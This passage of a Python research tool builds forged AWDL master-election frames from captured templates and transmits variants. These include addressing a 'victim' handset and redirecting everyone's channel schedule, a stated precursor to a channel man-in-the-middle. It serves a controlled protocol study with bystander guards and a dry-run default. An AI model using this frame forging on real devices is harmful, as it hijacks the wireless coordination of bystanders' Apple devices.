    want = 1 if weak else 0
    return best.get(want)


def radiotap_signal(header):
    """The dBm antenna signal in a radiotap header, or None.

    header  the radiotap header alone.

    Returns a signed integer in dBm, or None when the header does not carry the
    field. The present bitmaps are chained and each field has its own size and
    alignment, so the signal is not at a fixed offset; the loop walks bits 0 to
    5 in order, applying each alignment, and stops at bit 5.

    A device we can barely hear is a device that cannot hear us: transmission
    here is about a thousandth of a watt. Loudness is therefore the only field
    that bears on whether transmitting could affect somebody else, and it is
    what NEAR_DB is compared against.
    """
    if header is None or len(header) < 8:
        return None
    present = struct.unpack_from("<I", header, 4)[0]
    off, word = 8, present
    while (word >> 31) & 1:
        if off + 4 > len(header):
            return None
        word = struct.unpack_from("<I", header, off)[0]
        off += 4
    for bit, size, align in ((0, 8, 8), (1, 1, 1), (2, 1, 1), (3, 4, 2),
                             (4, 2, 2), (5, 1, 1)):
        if not (present >> bit) & 1:
            continue
        off += (-off) % align
        if bit == 5:
            if off >= len(header):
                return None
            return struct.unpack_from("b", header, off)[0]
        off += size
    return None


def on_frame(pkt):
    """Sniffer callback. One captured packet in, module state updated, nothing out.

    pkt   whatever the sniffer hands back; bytes(pkt) is the captured packet
          with its radiotap header still attached.

    Updates the module-level counters and, under state["lock"], the incumbent
    master and the chosen template. Every frame is stripped of radiotap, then of
    the FCS when radiotap says one is present, then checked as an AWDL action
    frame carrying element 24 before anything is read from it. Frames from
    --our-mac are counted as our own transmissions heard back and go no further.
    """
    raw = bytes(pkt)
    stats["frames"] += 1
    rl = radiotap_len(raw)
    if rl is None:
        stats["bad_radiotap"] += 1
        return
    frame = raw[rl:]
    if radiotap_says_fcs(raw[:rl]):
        # The capture keeps the FCS. Take it off here, once, so nothing
        # downstream ever sees it. Leaving it on makes the chain walker fail,
        # and it also makes every injected frame malformed: the template's old
        # FCS travels as payload, the adapter appends a new one, and the
        # receiver is handed four bytes of rubbish after the chain.
        if len(frame) <= FCS_LEN:
            stats["runt"] += 1
            return
        frame = frame[:-FCS_LEN]
        stats["fcs_stripped"] += 1
    if not is_awdl_action(frame):
        stats["not_awdl"] += 1
        return
    stats["awdl"] += 1
    if find_tlv(frame, 24)[0] is None:
        return
    stats["election_frames"] += 1
    d = decode(frame)
    if not d:
        return
    senders[d["sender"]] += 1
    if d.get("self_metric") is not None:
        self_metrics[d["sender"]] = d["self_metric"]
    nm = peer_name(frame)
    if nm:
        peer_names[d["sender"]] = nm
    sg = radiotap_signal(raw[:rl])
    if sg is not None and -100 < sg < 0:
        signals.setdefault(d["sender"], []).append(sg)
    if d["sender"] == ARGS.our_mac:
        stats["own_frames_seen"] += 1
        return
    if ARGS.template_from and d["sender"] != ARGS.template_from:
        return                                    # pinned template source
    with state["lock"]:
        if d["distance"] == 0:
            state["incumbent"] = d

    # A frame we would not be willing to transmit is a frame we must not copy.
    # Applying the same check to the template as to the finished claim means a
    # chain fault is reported against the sender that actually caused it,
    # rather than surfacing later as a mysterious self-check failure.
    ok, why = chain_ok(frame)
    if not ok:
        rejected[f"chain fault: {why}"] += 1
        return
    # What this template has to carry: the two election records always, plus
    # whatever this variant edits, plus anything the driver has said the rest of
    # the session will need. Those are two different questions and conflating
    # them loses a session, because the shared template is chosen during the V0
    # run and V0 needs nothing.
    #
    # `must` is what THIS variant cannot be built without. A frame missing one
    # of those is no use to this run and is rejected. V3 deletes element 7, so a
    # template without one cannot serve it.
    #
    # `want` is what the REST of the session would also like, given by the
    # driver. That is a preference, scored below, never a filter. Making it a
    # filter means a room with only the handset in it yields no template at all,
    # because only Apple devices emit element 33, so a session that could have
    # run five of its seven variants runs none of them.
    must = tuple(sorted(set((24, 5)) | set(NEEDS_TLV.get(ARGS.variant, ()))))
    want = set(must)
    if ARGS.needs_tlv:
        want |= {int(x) for x in ARGS.needs_tlv.split(",") if x.strip()}
    need = tuple(sorted(want))            # used by score() below, as a preference
    missing = [t for t in must if find_tlv(frame, t)[0] is None]
    if missing:
        rejected["missing TLV " + "+".join(str(m) for m in missing)] += 1
        return

    with state["lock"]:
        cur = state["template"]
        # Score the candidate, so the choice is made on merit rather than on
        # arrival order. Taking the last master indication frame heard puts the
        # choice in the hands of whichever frame happened to arrive at the end
        # of a one-second tick, which is how a session ends up with a handset
        # frame and finds V7 unbuildable from it.
        #   +4  carries every element the whole session needs
        #   +2  is a master indication frame, subtype 3, rather than a subtype 0
        #       periodic sync frame. A sync frame carries the election records
        #       too, but it is a synchronisation frame and not a master claim,
        #       so it is a weaker vehicle for this experiment
        #   +1  is an Apple device, which carries the richest element set
        def score(fr):
            if fr is None:
                return -1
            dd = decode(fr)
            sm = (dd or {}).get("self_metric")
            return ((4 if all(find_tlv(fr, t)[0] is not None for t in need) else 0)
                    + (2 if fr[OFF_SUBTYPE] == 3 else 0)
                    + (1 if sm is not None and sm >= 100 else 0))
        rank, cur_rank = score(frame), score(cur)
        if rank > cur_rank or (rank == cur_rank and cur is None):
            state["template"] = frame


def no_template_reason():
    """Say which of the several ways template selection can fail actually happened.

    Takes no arguments; reads the module-level counters and the rejection
    tallies. Returns a single string, ready to be passed to sys.exit.

    The distinctions matter because they have different remedies. A sniffer that
    saw no frames of any kind is an adapter or interface fault and has nothing
    to do with either device under test, so telling the operator to reopen a
    share sheet wastes the session. Frames but no AWDL is the channel. AWDL but
    no element 24 is the devices being idle. Election frames that were all
    rejected is a template problem, and every rejection reason is listed.
    """
    if stats["frames"] == 0:
        return (f"[!] the sniffer saw zero frames of ANY kind on {ARGS.iface} "
                f"in {LISTEN_S} s, not merely zero AWDL frames. Nothing at all "
                f"is reaching the capture, so this is the adapter or the "
                f"interface and not the phones. Check, in this order: the name "
                f"is right ('iw dev'), the interface is up, it is in monitor "
                f"mode and not managed mode, you are root, and NetworkManager "
                f"has not taken it back. Re-opening Quick Share or the AirDrop "
                f"sheet will not help with this one.")
    if stats["awdl"] == 0:
        return (f"[!] {stats['frames']} frames captured but not one was an "
                f"AWDL action frame. The adapter is fine, so this is the "
                f"channel or the phones. Confirm channel 44, and that Quick "
                f"Share and the AirDrop sheet are both open and on screen. The "
                f"AirDrop sheet times out after ten minutes.")
    if stats["election_frames"] == 0:
        return (f"[!] {stats['awdl']} AWDL action frames heard, none carrying "
                f"TLV 24, the election block. AWDL is up but nobody is "
                f"advertising an election. Re-open the AirDrop sheet.")
    if ARGS.template_from and ARGS.template_from not in senders:
        return (f"[!] --template-from {ARGS.template_from} was given but that "
                f"address never transmitted in the window. Heard instead: "
                f"{', '.join(senders) or 'nobody'}. Drop the flag, or use one "
                f"of those addresses.")
    if rejected:
        lines = "\n".join(f"      {n:5d}  {r}"
                           for r, n in rejected.most_common())
        return (f"[!] {stats['election_frames']} election frames heard but not "
                f"one was usable as a template:\n{lines}\n"
                f"    A frame we would refuse to transmit is a frame we must "
                f"not copy either. Retain the capture with the run record.")
    return (f"[!] {stats['election_frames']} election frames heard but every "
            f"one came from --our-mac {ARGS.our_mac}. Nothing to copy.")


def old_master_addr(frame):
    """The leader address the template already names, from element 5 value offset 5.

    frame   the 802.11 frame. Returns six raw bytes, or None if the frame
    carries no element 5. build_claim uses this as the search pattern for its
    global rewrite, which is why it is read from the record rather than assumed.
    """
    o5, _ = find_tlv(frame, 5)
    if o5 is None:
        return None
    return frame[o5 + T5_MASTER_MAC:o5 + T5_MASTER_MAC + 6]


def chain_ok(frame):
    """Check that the element chain walks cleanly and both election records survive.

    frame   the 802.11 frame, radiotap and FCS already removed.

    Returns (ok, why). why is "" when ok is True and names the fault otherwise.

    Worth checking because build_claim rewrites the old master address
    everywhere it appears, and if that address were a degenerate byte pattern
    the replacement would trample the length fields and silently produce a
    frame that means nothing. Better to abort than to transmit rubbish and then
    have to explain a null result.

    A short remainder after the last TLV is normal and is not an error. Real
    senders leave either nothing or eight zero bytes of padding. Anything else
    left over, and any declared length that overruns, is an error.
    """
    entries, end, note = tlv_walk(frame)
    if note:
        t, ln, off = entries[-1]
        return False, (f"TLV chain overruns: type {t} at offset {off} declares "
                       f"{ln} bytes, only {len(frame) - off - TLV_HDR} remain")
    trailer = frame[end:]
    if len(trailer) >= TLV_HDR and any(trailer):
        return False, (f"{len(trailer)} unexplained bytes after the last TLV "
                       f"(0x{trailer.hex()}). A stale FCS left on the template "
                       f"is the usual cause")
    if len(trailer) > MAX_PAD:
        return False, (f"{len(trailer)} bytes of trailing padding, more than "
                       f"the {MAX_PAD} any real sender has ever used")
    if find_tlv(frame, 24)[0] is None:
        return False, "TLV 24 missing after rewrite"
    if find_tlv(frame, 5)[0] is None:
        return False, "TLV 5 missing after rewrite"
    return True, ""


def build_claim(template, our_mac, counter, metric):
    """Rewrite a captured frame into a master claim from our own address.

    template  a genuine AWDL action frame carrying both election records.
    our_mac   six raw bytes, the address that will claim mastery.
    counter   the election counter to write, an unsigned 32-bit value.
    metric    the metric to write, an unsigned 32-bit value.

    Returns a new bytes object of exactly len(template) bytes. Nothing that is
    not listed below is touched, so everything outside the election records
    stays byte-identical to a frame the receiver has already accepted.

    First, every occurrence of the leader address the template already names is
    replaced with our_mac, wherever it appears in the frame. That is a global
    byte substitution, so it is done only when the old address is plausible:
    not our own address, not all zeros, not all ones, and not multicast. Any of
    those would match far too much of the frame and trample the length fields.

    Then, at fixed offsets:

      frame[10:16]                     802.11 addr2, the transmitter
      element 24 value offset  0       elected leader        <- our_mac
      element 24 value offset  6       crediting neighbour   <- our_mac
      element 24 value offset 12       election counter      <- counter
      element 24 value offset 16       hop distance          <- 0, claiming
                                       leadership
      element 24 value offset 20       leader metric         <- metric
      element 24 value offset 24       sender metric         <- metric
      element 24 value offset 36       sender counter        <- counter
      element  5 value offset  3       hop distance          <- 0
      element  5 value offset  5       elected leader        <- our_mac
      element  5 value offset 11       leader metric         <- metric
      element  5 value offset 15       sender metric         <- metric

    Element 5 is only written when the template carries one. Writing both
    records is what makes V0 a clean single-variable control for V10 and V11:
    the two records agree on the metric and on the distance, and the variant is
    then the only thing that makes them disagree.

    Raises SystemExit if element 24 cannot be found after the global rewrite,
    which means the chain has been broken and the frame must not be transmitted.
    """
    buf = bytearray(template)
    old = old_master_addr(template)
    # Only do the global rewrite for a plausible address. All zeros, all ones
    # or a multicast address would match far too much of the frame.
    plausible = (old is not None and old != our_mac
                 and old not in (b"\x00" * 6, b"\xff" * 6)
                 and not (old[0] & 0x01))
    if plausible:
        i = 0
        while True:
            j = buf.find(old, i)
            if j < 0:
                break
            buf[j:j + 6] = our_mac
            i = j + 1
    o24, _ = find_tlv(buf, 24)
    o5, _ = find_tlv(buf, 5)
    if o24 is None:
        raise SystemExit(
            "[!] the template's TLV chain broke while rewriting the master "
            "address. Pick a different template with --template-from <mac>, "
            "and record it, because this should not happen on a real frame.")
    buf[10:16] = our_mac
    buf[o24 + T24_MASTER_MAC:o24 + T24_MASTER_MAC + 6] = our_mac
    buf[o24 + T24_OTHER_MAC:o24 + T24_OTHER_MAC + 6] = our_mac
    struct.pack_into("<I", buf, o24 + T24_MASTER_COUNTER, counter)
    struct.pack_into("<I", buf, o24 + T24_DISTANCE, 0)
    struct.pack_into("<I", buf, o24 + T24_MASTER_METRIC, metric)
    struct.pack_into("<I", buf, o24 + T24_SELF_METRIC, metric)
    struct.pack_into("<I", buf, o24 + T24_SELF_COUNTER, counter)
    if o5 is not None:
        buf[o5 + T5_DISTANCE] = 0
        buf[o5 + T5_MASTER_MAC:o5 + T5_MASTER_MAC + 6] = our_mac
        struct.pack_into("<I", buf, o5 + T5_MASTER_METRIC, metric)
        struct.pack_into("<I", buf, o5 + T5_SELF_METRIC, metric)
    return bytes(buf)


# ---------------------------------------------------------------- variants

# Which element a variant edits, by element type number, so a template can be
# checked against the whole session's needs before a single frame is
# transmitted. Variants not listed here can be built from any election frame.
#   V3, V6   element 7, HT capabilities
#   V7       element 33, VHT capabilities. Only Apple devices emit it
#   V10      element 5, the version-1 record
#   V11      elements 5 and 24, both records
#   V12      element 18, the standalone channel sequence
NEEDS_TLV = {"V3": (7,), "V6": (7,), "V7": (33,),
             "V10": (5,), "V11": (5, 24), "V12": (18,)}

# The operator-facing one-line description of each variant. Printed at the top
# of every run and copied verbatim into the run manifest, so these strings are
# part of the recorded output of a session. The full catalogue, with the field
# each variant perturbs and the outcome on each stack, is in the module
# docstring above.
VARIANTS = {
    "V0": "control, nothing changed beyond the election fields",
    "V1": "AWDL version byte 0x10 -> 0x20",
    "V2": "AWDL type byte 0x08 -> 0x09",
    "V3": "TLV 7 (HT Capabilities) removed entirely",
    "V4": "a malformed TLV inserted before every other TLV",
    "V5": "unicast to --victim-mac instead of broadcast",
    # V3 is the divergence: Apple accepted a master claim with element 7
    # deleted and Google's stack did not. But V3 changes two things at once,
    # the identity of an element and the length of the frame, so a rule about
    # length alone cannot yet be ruled out. V6 and V7 separate the two. V6 was
    # transmitted and refused; V7 never was, because no template carrying
    # element 33 was selected.
    "V6": "TLV 7 kept in place but relabelled to an unused type, so the frame "
          "is exactly as long as the control and every other block is "
          "untouched. Isolates the identity of TLV 7 from the length of the "
          "frame.",
    "V7": "TLV 33 (VHT Capabilities) removed instead of TLV 7. A different "
          "radio-capability block of almost the same size, equally irrelevant "
          "to the election. If this is accepted and V3 is refused, the rule is "
          "about TLV 7 specifically and not about a short frame.",
    #
    # V5 is the second divergence: Google's stack acted on a frame addressed to
    # an AWDL address it had abandoned eight minutes and twenty-one rotations
    # earlier. Two explanations fit, and V8 and V9 would separate them. Neither
    # was transmitted in the reported campaign, so no outcome is claimed for
    # either and the question V5 raises is left open.
    "V8": "unicast to an address neither device has ever held. If it is still "
          "obeyed, the destination is not examined at all, and address "
          "rotation buys nothing.",
    "V9": "unicast to the OTHER device's address, given by --other-mac. A "
          "frame explicitly addressed to somebody else.",
    #
    # Every AWDL frame carries TWO election records, element 5 and element 24,
    # and on every genuine device captured for this study they agree. That is
    # exactly why passive listening cannot say which one governs the decision.
    # The two published descriptions of this protocol disagree with each other:
    # one gives largest metric wins, which describes element 5, and the other
    # gives counter first then metric, which describes element 24.
    #
    # If Apple resolves on one record and Google on the other, neither is
    # defective. Each is a faithful reading of a different published account of
    # the same protocol, and the divergence has a cause rather than merely a
    # measurement.
    #
    # Both must be run with --counter-delta -1 so the counter LOSES. The
    # counter exists only in element 24 and is compared before the metric, so
    # with a winning counter the metric never gets a say and the result means
    # nothing.
    "V10": "the two election records disagree: block 24 says win, block 5 says "
           "lose. Adopted only by an implementation that reads block 24.",
    "V11": "the mirror: block 5 says win, block 24 says lose. Adopted only by "
           "an implementation that reads block 5.",
    #
    # A cut-down channel redirection: win the election, then publish a schedule
    # pointing somewhere the schedule did not previously go. If either stack
    # follows it, a channel man-in-the-middle is worth building. If neither
    # does, that is a measured compensating defence.
    #
    # The reported campaign transmitted V12 but the result was INCONCLUSIVE.
    # The second adapter parked on the target channel captured none of the
    # injected frames in any window, so neither "followed" nor "did not follow"
    # can be claimed. Verify that the second adapter is receiving on the target
    # channel before repeating this variant.
    "V12": "win the election, then tell everyone to meet on a channel where "
           "nobody is. Does either implementation follow the schedule it is "
           "told to follow?",
}

# A locally administered address in a range neither device under test can be
# assigned, used as the destination for V8. Fixed rather than random, so two
# sessions are comparable.
NEVER_OWNED = "06:11:22:33:44:55"


# Where V12 sends everyone, overwritten from --chanseq-to in main(). A list of
# one so that apply_variant can read it without a global statement.
#
# Default 6 rather than a channel nobody uses, for one reason: "nobody moved"
# has to be distinguishable from "we could not have heard them if they had".
# The Apple device genuinely uses channel 6, so the second adapter can sit
# there and hear traffic, which makes a null result readable. An empty channel
# gives an answer that cannot be read either way. This is exactly the check
# that failed in the reported V12 run, which is why that run is inconclusive.
ARGS_CHANSEQ_TO = [6]

# The channel schedule appears twice in every frame. This is the offset of the
# second copy within the element 4 value, after the fixed synchronisation
# fields. Confirmed against both a genuine Apple frame and a genuine handset
# frame.
SYNC_CHANSEQ_OFF = 33


def _schedule_slots(buf, at):
    """(slot count, entry width, first entry offset) for a schedule at `at`.

    buf   the frame being edited.
    at    absolute offset of the schedule header within buf.

    Returns a 3-tuple, or None if the bytes there are not a plausible schedule.
    The six-byte header is: slot count minus one (1 byte), encoding (1),
    duplicate (1), step (1), then a two-byte fill value. Slots follow
    immediately. Both encodings seen in this study use two bytes per slot, so
    the width is returned as a constant 2 rather than derived from the encoding
    byte; a schedule in a one-byte encoding would be rejected downstream by
    redirect_schedule failing to find a donor pattern.
    """
    if at + 6 > len(buf):
        return None
    slots = buf[at] + 1
    if not 1 <= slots <= 64:
        return None
    if at + 6 + 2 * slots > len(buf):
        return None
    return slots, 2, at + 6


def redirect_schedule(buf, channel):
    """Point every active slot of EVERY copy of the schedule at one channel.

    buf      a bytearray holding the frame; modified in place.
    channel  the target channel number.

    Returns the number of slots rewritten, summed across both copies. Zero means
    nothing was changed, and apply_variant turns that into NotApplicable.

    No length is ever altered: only existing slot bytes are overwritten.

    Two things matter here.

    The schedule appears TWICE in every frame: once as the standalone element
    18, and once embedded in the synchronisation element 4 at value offset 33.
    They are not always in the same encoding. A genuine Apple frame writes
    element 18 as (channel, operating class) pairs and the copy inside element 4
    in an older form where channel 44 is written as 46. A genuine handset frame
    uses the same encoding in both. Rewriting only element 18 produces a frame
    that says two contradictory things, and the copy a receiver actually uses
    for its timing is the one left untouched.

    And a byte pattern is never invented. The pattern for the target channel is
    copied from a slot the frame already contains, taken separately from each
    copy in that copy's own encoding, matching on either byte of the pair. If
    the target channel appears in neither, the function writes nothing and the
    variant is refused. Guessing the encoding would produce a frame no device
    would parse, and the run would then measure our own malformed frame rather
    than anything about AWDL.

    Idle slots, which are all-zero, are left idle: rewriting them would change
    the duty cycle as well as the channel, and no result could be attributed to
    the channel alone.
    """
    written = 0
    places = []
    o18, l18 = find_tlv(buf, 18)
    if o18 is not None:
        places.append(o18)
    o4, l4 = find_tlv(buf, 4)
    if o4 is not None and l4 is not None and l4 > SYNC_CHANSEQ_OFF + 6:
        places.append(o4 + SYNC_CHANSEQ_OFF)

    for at in places:
        got = _schedule_slots(buf, at)
        if not got:
            continue
        slots, width, first = got
        # What does a slot for the target channel look like HERE? Learn it from
        # this copy, in this copy's own encoding.
        pattern = None
        for i in range(slots):
            e = buf[first + width * i: first + width * i + width]
            if channel in (e[0], e[1]):
                pattern = bytes(e)
                break
        if pattern is None:
            continue
        for i in range(slots):
            at_i = first + width * i
            if any(buf[at_i:at_i + width]):          # leave idle slots idle
                buf[at_i:at_i + width] = pattern
                written += 1
    return written


def apply_variant(frame, variant, victim_mac, other_mac=None):
    """Apply exactly one variant's change to a frame build_claim has produced.

    frame       the master claim, as returned by build_claim.
    variant     one of the keys of VARIANTS, "V0" through "V12".
    victim_mac  the handset's current AWDL address as text, needed by V5 only.
    other_mac   the other study device's address as text, needed by V9 only.

    Returns a new bytes object. Every edit and the offset it lands on:

      V0   nothing
      V1   frame offset 29, the AWDL version byte, set to 0x20
      V2   frame offset 28, the AWDL type byte, set to 0x09
      V3   element 7 deleted: three header bytes and the whole value, so the
           frame shortens by 3 + len(value)
      V4   three bytes FE FF FF inserted at frame offset 40, ahead of every
           element. Type 0xFE with a declared length of 0xFFFF cannot fit, so
           the chain is deliberately broken from the first element onwards
      V5   frame offsets 4 to 9, 802.11 addr1, set to victim_mac
      V6   one byte at the type byte of element 7, 0x07 set to 0xE0. Neither
           length nor value is touched, so the frame is exactly as long as the
           control
      V7   element 33 deleted in full
      V8   frame offsets 4 to 9 set to NEVER_OWNED
      V9   frame offsets 4 to 9 set to other_mac
      V10  element 5 value offsets 11 and 15 set to 60, so the version-1 record
           loses while the version-2 record keeps the winning metric
      V11  element 24 value offsets 20 and 24 set to 60 and element 5 value
           offsets 11 and 15 set to 900, the mirror of V10
      V12  every active slot of both copies of the channel schedule redirected
           to ARGS_CHANSEQ_TO[0], via redirect_schedule

    Raises NotApplicable when the template or the arguments do not admit this
    variant: no element 7 for V3 or V6, no element 33 for V7, no address for V5
    or V9, an incomplete election record for V10 or V11, or no slot on the
    target channel for V12. That is not a failure and no retry will change it;
    main() turns it into exit code EXIT_NA so the driver skips this variant and
    keeps the rest of the session.

    Raises SystemExit on an unknown variant name.
    """
    buf = bytearray(frame)
    if variant == "V0":
        pass
    elif variant == "V1":
        buf[OFF_VERSION] = 0x20
    elif variant == "V2":
        buf[OFF_TYPE] = 0x09
    elif variant == "V3":
        o7, l7 = find_tlv(buf, 7)
        if o7 is None:
            raise NotApplicable("V3 deletes TLV 7 and this template has none")
        del buf[o7 - 3:o7 + l7]            # type byte, 2 length bytes, value
    elif variant == "V4":
        # Type 0xfe, declared length 0xffff, which cannot fit in any frame. The
        # parser should fail at the first element and, per the disassembly of
        # the shipped native library, stop reading the frame there.
        buf[TLV_START:TLV_START] = bytes([0xFE, 0xFF, 0xFF])
    elif variant == "V5":
        if not victim_mac:
            raise NotApplicable("V5 needs --victim-mac, the Pixel's current "
                                "AWDL address, and none was given")
        buf[4:10] = bytes.fromhex(victim_mac.replace(":", ""))
    elif variant == "V6":
        o7, l7 = find_tlv(buf, 7)
        if o7 is None:
            raise NotApplicable("V6 relabels TLV 7 and this template has none")
        buf[o7 - 3] = 0xE0                 # the type byte only, nothing else
    elif variant == "V7":
        o33, l33 = find_tlv(buf, 33)
        if o33 is None:
            raise NotApplicable(
                "V7 deletes TLV 33 and this template has none. Only Apple "
                "devices emit TLV 33: measured, 7235 of 7235 Apple frames "
                "carry it and 0 of 4851 Google frames do. This template came "
                "from the Pixel.")
        del buf[o33 - 3:o33 + l33]
    elif variant == "V8":
        buf[4:10] = bytes.fromhex(NEVER_OWNED.replace(":", ""))
    elif variant == "V10":
        o5, l5 = find_tlv(buf, 5)
        if o5 is None or l5 is None or l5 < T5_SELF_METRIC + 4:
            raise NotApplicable("V10 needs a full election block 5")
        struct.pack_into("<I", buf, o5 + T5_MASTER_METRIC, 60)
        struct.pack_into("<I", buf, o5 + T5_SELF_METRIC, 60)
    elif variant == "V11":
        o24, l24 = find_tlv(buf, 24)
        o5, l5 = find_tlv(buf, 5)
        if o24 is None or o5 is None or l5 is None \
                or l5 < T5_SELF_METRIC + 4:
            raise NotApplicable("V11 needs both election blocks in full")
        struct.pack_into("<I", buf, o24 + T24_MASTER_METRIC, 60)
        struct.pack_into("<I", buf, o24 + T24_SELF_METRIC, 60)
        struct.pack_into("<I", buf, o5 + T5_MASTER_METRIC, 900)
        struct.pack_into("<I", buf, o5 + T5_SELF_METRIC, 900)
    elif variant == "V12":
        n = redirect_schedule(buf, ARGS_CHANSEQ_TO[0])
        if not n:
            raise NotApplicable(
                f"channel {ARGS_CHANSEQ_TO[0]} does not appear anywhere in "
                f"this template's schedule, so there is no known byte pattern "
                f"for it and inventing one would produce a frame no device "
                f"would parse. Choose a channel the template already uses.")
    elif variant == "V9":
        if not other_mac:
            raise NotApplicable("V9 needs --other-mac, the other device's "
                                "address, and none was given")
        buf[4:10] = bytes.fromhex(other_mac.replace(":", ""))
    else:
        raise SystemExit(f"[!] unknown variant {variant}")
    return bytes(buf)


def advance(frame, seq, delta_us):
    """Make a repeated frame look live rather than replayed.

    frame     the finished claim.
    seq       the 802.11 sequence number, 0 to 4095.
    delta_us  microseconds elapsed since the burst began.

    Returns a new bytes object of the same length. Two edits:

      frame offset 22        802.11 sequence control. The sequence number
                             occupies the top 12 bits, hence the shift by 4
      frame offsets 32..39   the two AWDL timestamps in the fixed header, at
                             DOT11_HDR + 8 and + 12, each u32 little-endian and
                             each advanced by delta_us with 32-bit wraparound

    The receiver forgets a peer it has not heard from for 96 availability
    windows, about 1.5 seconds, so leadership is held by resending every 300 ms
    with these fields moving.
    """
    buf = bytearray(frame)
    struct.pack_into("<H", buf, 22, (seq & 0x0FFF) << 4)
    at = DOT11_HDR + 8
    phy, target = struct.unpack_from("<II", buf, at)
    struct.pack_into("<II", buf, at,
                     (phy + delta_us) & 0xFFFFFFFF,
                     (target + delta_us) & 0xFFFFFFFF)
    return bytes(buf)


def main():
    """Run one variant: listen, choose a template, build, check, and transmit.

    Reads the command line, then in order: reuses or builds one template frame,
    takes a census of the room and refuses to transmit if an unidentified device
    is close enough to be affected, derives the counter from the incumbent,
    builds the claim, applies the variant, checks the chain, writes the exact
    bytes to disk, and only then transmits for --duration seconds. Without
    --transmit it stops after writing the frame.

    Returns None. Exits EXIT_UNSAFE when a bystander is present, EXIT_NA when
    the variant cannot be built from this template, and EXIT_FAILED when the
    frame about to be transmitted fails its own chain check.
    """
    global ARGS
    ap = argparse.ArgumentParser()
    ap.add_argument("--iface", required=True,
                    help="the monitor-mode interface to listen and transmit "
                         "on, e.g. wlan1. Required. It must already be in "
                         "monitor mode, on the channel under test, and with "
                         "its transmit power turned down; this tool checks "
                         "none of that and session.py is what does.")
    ap.add_argument("--variant", required=True, choices=sorted(VARIANTS),
                    help="which crafted frame to build, V0 to V12. Required. "
                         "V0 is the control and every session should include "
                         "it. V3, V5, V6, V10 and V11 are the rows the paper "
                         "reports; V7, V8 and V9 were never transmitted and "
                         "V12 returned an inconclusive result. See the module "
                         "docstring for the full catalogue.")
    ap.add_argument("--our-mac", default="02:02:02:02:02:02",
                    help="the address that claims mastery, written into both "
                         "election records and into 802.11 addr2. Default "
                         "02:02:02:02:02:02, a locally administered address "
                         "that no real device holds, which is what makes our "
                         "own frames identifiable in the capture and in the "
                         "handset's log. Change it only if something else in "
                         "the room already uses it.")
    ap.add_argument("--victim-mac", default=None,
                    help="the handset's current AWDL interface address, needed "
                         "by V5 and ignored by every other variant. Default "
                         "none, which makes V5 not applicable. Read it from "
                         "the handset's own log line 'Starting mosey0 at'. It "
                         "changes whenever the daemon restarts, so take it at "
                         "the start of the session and stop if it moves.")
    ap.add_argument("--other-mac", default=None,
                    help="the other study device's current AWDL address, "
                         "needed by V9 and ignored otherwise. Default none, "
                         "which makes V9 not applicable. It must be one of your "
                         "own devices: V9 is the only variant that names a "
                         "target, so it is the only one that could aim a "
                         "forged frame at a bystander.")
    ap.add_argument("--template-from", default=None,
                    help="only build the template from this sender address. "
                         "Default none, meaning any sender is eligible and the "
                         "best-scoring frame wins. Set it to pin the template "
                         "to the Apple device, which carries the richest "
                         "element set and is the only source of element 33.")
    ap.add_argument("--template-file", default=None,
                    help="path to the one saved template shared by every run "
                         "of a session. The first run writes it, every later "
                         "run reads it and ignores what it hears. Default "
                         "none, meaning each run builds its own template, "
                         "which is almost never what you want: runs that "
                         "copied different frames are not a comparison and the "
                         "difference gets blamed on the variant. Always pass "
                         "it, and pass the same path to every variant.")
    ap.add_argument("--metric", type=int, default=600,
                    help="the metric written into both election records for "
                         "our forged master. Default 600, chosen to beat the "
                         "Apple device's own metric, which sits in the 500s, "
                         "without being implausible. V10 and V11 overwrite one "
                         "record with 60 or 900 on top of this. Raise it only "
                         "if the incumbent in your room advertises more.")
    ap.add_argument("--counter-delta", type=int, default=5000,
                    help="added to the incumbent's election counter to get "
                         "ours. Default 5000, comfortably winning. Set it to "
                         "-1 for V10 and V11, where the counter must LOSE so "
                         "that the metric is the only field left to decide: "
                         "the counter lives only in record 24 and is compared "
                         "first, so a winning counter makes those two variants "
                         "meaningless. The derived counter is clamped at zero.")
    ap.add_argument("--rate-ms", type=int, default=300,
                    help="milliseconds between transmitted frames. Default "
                         "300. The receiver forgets a peer it has not heard "
                         "from for 96 availability windows, about 1.5 seconds, "
                         "so anything much slower loses the claim between "
                         "frames. Faster mainly costs airtime.")
    ap.add_argument("--duration", type=int, default=30,
                    help="seconds to transmit for. Default 30, which is long "
                         "enough for the receiver to adopt, publish its own "
                         "frames and be counted. Longer runs affect every "
                         "Apple device in range for longer.")
    ap.add_argument("--outdir", default=".",
                    help="directory for this run's transcript, frame, manifest "
                         "and room census. Default the current directory. Use "
                         "one directory per session so the files of the "
                         "thirteen variants sit together.")
    ap.add_argument("--transmit", action="store_true",
                    help="actually put frames on the air. Off by default, and "
                         "off means the tool listens, builds the frame, prints "
                         "the chain and stops. Dry-run every variant of a plan "
                         "before transmitting any of it.")
    ap.add_argument("--chanseq-to", type=int, default=6,
                    help="the channel V12 tells everybody to move to; ignored "
                         "by every other variant. Default 6. It must be a "
                         "channel the template's schedule already visits, "
                         "because the slot's byte pattern is copied from the "
                         "frame rather than invented, and V12 is refused "
                         "otherwise. Choose a channel a second adapter can "
                         "sit on and hear, or a null result cannot be told "
                         "apart from a deaf receiver.")
    ap.add_argument("--needs-tlv", default=None,
                    help="comma separated element types the chosen template "
                         "must carry, across EVERY variant the session intends "
                         "to run, not just this one. Default none. Set it to "
                         "the union for the whole plan, e.g. 5,7,18,24,33. "
                         "Without it the template is picked during the V0 run, "
                         "which needs nothing, and a later variant then turns "
                         "out to be unbuildable from it.")
    ap.add_argument("--names-file", default=None,
                    help="path to a small JSON file remembering which address "
                         "advertised which device name. Default none, meaning "
                         "nothing is remembered between runs. Only about one "
                         "frame in five carries a name, so a thin listening "
                         "window may not see it; pass the same path to every "
                         "run of a session so a name learnt in run 1 is still "
                         "known in run 12.")
    ap.add_argument("--ours", default=None,
                    help="comma separated addresses already known to belong to the two devices under test. Default none. They rotate their addresses every few seconds, so without this the bystander guard counts our own devices as strangers and stops the session. session.py fills it in from its roll call.")
    ap.add_argument("--allow-bystanders", action="store_true",
                    help="transmit even when an unidentified device is close "
                         "enough to be affected. Off by default, and it should "
                         "stay off: the guard exists because an accepted claim "
                         "takes over the AWDL leadership of every Apple device "
                         "in range. Use it only when every address in the "
                         "printed roll call has been identified in person.")
    ARGS = ap.parse_args()
    ARGS_CHANSEQ_TO[0] = ARGS.chanseq_to

    conf.iface = ARGS.iface
    our_mac = bytes.fromhex(ARGS.our_mac.replace(":", ""))
    os.makedirs(ARGS.outdir, exist_ok=True)
    tag = ARGS.variant

    # Everything from here on is written to a transcript as well as the
    # terminal. One file per variant, appended to, so a repeat run of the same
